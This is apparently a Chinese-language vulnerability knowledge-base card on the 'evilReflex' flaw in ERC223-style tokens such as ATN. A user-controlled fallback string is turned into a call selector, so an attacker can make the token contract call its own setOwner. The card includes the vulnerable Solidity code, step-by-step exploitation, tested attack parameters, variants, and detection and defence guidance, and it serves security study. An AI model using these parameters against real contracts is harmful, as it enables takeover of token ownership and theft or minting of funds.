---
id: blockchain-solidity-evilreflex-selector-call-self-owner-takeover
title: Solidity evilReflex：可控函数选择器 call 以合约自身身份调用 setOwner 接管 token 合约
type: scenario
domain: blockchain
path: blockchain/solidity
technique: solidity-evilreflex-arbitrary-call-selector-self-authorization-bypass
tags:
- blockchain
- solidity
- evm
- call-injection
- access-control
- erc223
- token
- owner-hijack
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V895
  verified_at: '2026-11-17T08:23:28+08:00'
  notes: 已对照原文与 3 张图核对：transferFrom 中 receiver.call.value(0)(bytes4(keccak256(_custom_fallback)), _from, _amount, _data) 的用户可控选择器、isAuthorized 首条 src==address(this) 放行、_from 对齐 setOwner(address) 首参均与原文一致；图01 owner=0x0b896C...E470、图02 transferFrom 参数（_from=0xAb84...、_amount=0、_data=0x00...、_custom_fallback="setOwner(address)"）、图03 owner=0xAb84...5cb2 与卡一致。核对中修正 PoC 的 _to 说明：图02 显示复现调用的是自行部署的代币实例（0xd9145CCE52D386f254...），原文 0x461733...22546 仅为 Etherscan 源码链接，非复现的 _to。未复跑；原文未给受影响版本。
url: /docs/blockchain/solidity/blockchain-solidity-evilreflex-selector-call-self-owner-takeover/
draft: false
kb_aliases:
- evilReflex
- call 注入攻击
- 可控函数选择器
- _custom_fallback
- ERC223 回调任意调用
- ATN 代币 owner 接管
- this.call 权限绕过
---

## 一句话结论

ERC223 代币的 `transferFrom` 把用户可控的 `_custom_fallback` 直接当作函数选择器、并以代币合约自身为调用方执行 `receiver.call.value(0)(...)`；攻击者把 `_to` 设为代币合约自身、`_custom_fallback` 设为 `setOwner(address)`、`_from` 设为攻击地址，就让代币合约“自己调用自己”的 `setOwner`，`msg.sender == address(this)` 使 `isAuthorized()` 直接放行，owner 被改为攻击者，从而可任意转账/增发 token 并绕过 `onlyOwner` 类检查。

## 原理

- EVM 的 `address.call(data)` 会原样发送 calldata：前 4 字节是函数选择器（Keccak-256 签名前 4 字节），目标合约据此分派函数；`call` 不校验参数个数与类型，多余参数被忽略，缺少参数按零值处理。
- 漏洞合约 `transferFrom(address _from, address _to, uint256 _amount, bytes _data, string _custom_fallback)` 在 `_to` 是合约时执行：
  `ERC223ReceivingContract receiver = ERC223ReceivingContract(_to);`
  `receiver.call.value(0)(bytes4(keccak256(_custom_fallback)), _from, _amount, _data);`
  这里 `_custom_fallback` 完全由调用者控制，被直接转成选择器，等价于“让 `_to` 执行任意函数”。
- 攻击者取 `_to = 代币合约自身`，则这行 `call` 变成代币合约对自身的外部调用，进入 `setOwner(address)` 时 `msg.sender` 是代币合约地址。
- `setOwner` 由 `auth` 修饰：`require(isAuthorized(msg.sender, msg.sig))`；`isAuthorized` 的第一条判断是 `if (src == address(this)) return true;`，即合约自身调用无条件放行。因此 `msg.sender == address(this)` 让攻击者绕过授权。
- 参数按 ABI 顺序对齐：`setOwner(address)` 只有一个参数，`call` 传入的 `_from` 正好落在该参数位置，`_amount`、`_data` 被忽略；所以 `_from` 即新的 owner。
- 同类模式：`info(bytes data){ this.call(data); }` 中外部可控的 `data` 可构造 `secret()` 选择器，使 `require(this == msg.sender)` 成立；`approveAndCallcode(..., bytes _extraData)` 中 `_spender.call(_extraData)` 可调用 `approve`/`transfer`；`logAndCall(..., string _fallback)` 中 `_fallback` 直接做选择器。根因都是把用户可控的 calldata/选择器交给 `call`。

## 触发条件

- 合约把外部可控的 `bytes`/字符串（函数名或原始 calldata）直接传给 `call`，且没有选择器白名单。
- 存在受保护函数（如 `setOwner`）的授权逻辑信任 `msg.sender == address(this)`、`tx.origin` 或未校验参数来源。
- 攻击者能指定调用目标（`_to`）为合约自身或可被利用的地址。
- 目标函数参数可由攻击者控制的前几个 call 参数对齐（EVM 忽略多余参数）。

## 利用步骤

1. 审计合约中所有 `call`/`delegatecall`，找用户可控的 calldata、函数名或选择器参数。
2. 找到希望以合约身份调用的敏感函数（owner 修改、mint、withdraw、approve 等），算出其函数选择器。
3. 构造交易：让可控字段等于 `setOwner(address)` 之类的函数签名，调用目标设为合约自身（或让 `call` 的接收者为自身）。
4. 让 call 的第一个地址参数等于攻击者地址；多余参数随意填（如 0、空 bytes）。
5. 查询 owner 变为攻击者后，调用 owner 权限函数转移/增发 token。

## PoC

```solidity
// 漏洞点（ATN 代币，Solidity 0.4.x）
function transferFrom(address _from, address _to, uint256 _amount, bytes _data, string _custom_fallback) public returns (bool success) {
    ...
    if (isContract(_to)) {
        ERC223ReceivingContract receiver = ERC223ReceivingContract(_to);
        receiver.call.value(0)(bytes4(keccak256(_custom_fallback)), _from, _amount, _data);
    }
    ...
}

// 授权判断
function isAuthorized(address src, bytes4 sig) internal view returns (bool) {
    if (src == address(this)) { return true; }   // 合约自身调用直接放行
    else if (src == owner) { return true; }
    ...
}
```

攻击参数（Remix 在 Rinkeby 上实测）：

```text
_from            = 攻击者地址
_to              = 代币合约自身地址（复现中为 Remix 部署的实例，图02 为 0xd9145CCE52D386f254...；原文 0x461733...22546 只是 Etherscan 源码链接）
_amount          = 0
_data            = 0x0000000000000000
_custom_fallback = "setOwner(address)"
```

执行后 `owner` 从 `0x0b896C359adF4BB1c19c7dfd41Dc35dc9216E470` 变为攻击者地址 `0xAb8483F64d9C6d1EcF9b849Ae677dD3315835cb2`。

## 变体与关联

- 变体：`info(bytes data){ this.call(data); }` 直接把整个 calldata 交给合约自身，可调用任意自调用保护函数。
- 变体：`logAndCall` 用 `_fallback` 字符串做选择器，配合 EVM 忽略多余参数调用任意函数。
- 变体：`approveAndCallcode` 的 `_spender.call(_extraData)` 可让 token 合约调用 `approve`/`transfer` 等。
- 关联：[[blockchain-solidity-reentrancy-withdraw-call-before-zero-drain]]（同为 `call` 使用不当，但方向是重入）；[[blockchain-solidity-txorigin-msgsender-owner-hijack]]（授权判断信任错误身份）。

## 检测与防御

- 检测：审计 `call` 的第一个参数是否来自用户输入（bytes、string 函数名、`msg.sig`）；出现 `this.call(data)`、`bytes4(keccak256(userInput))` 即高危。
- 检测：授权函数中出现 `src == address(this)`、`tx.origin == owner` 等可被自调用/钓鱼绕过的判断。
- 防御：不要用用户输入构造 calldata 或函数选择器；如必须回调，使用固定函数签名/白名单并校验参数类型与数量。
- 防御：授权不要仅凭 `msg.sender == address(this)` 放行，改用显式角色与最小权限；owner 变更等敏感操作增加多签/事件审计。
- 加固：使用 ERC20/ERC223 标准实现中经过审计的 `transferAndCall`；对回调目标做白名单与重入保护。
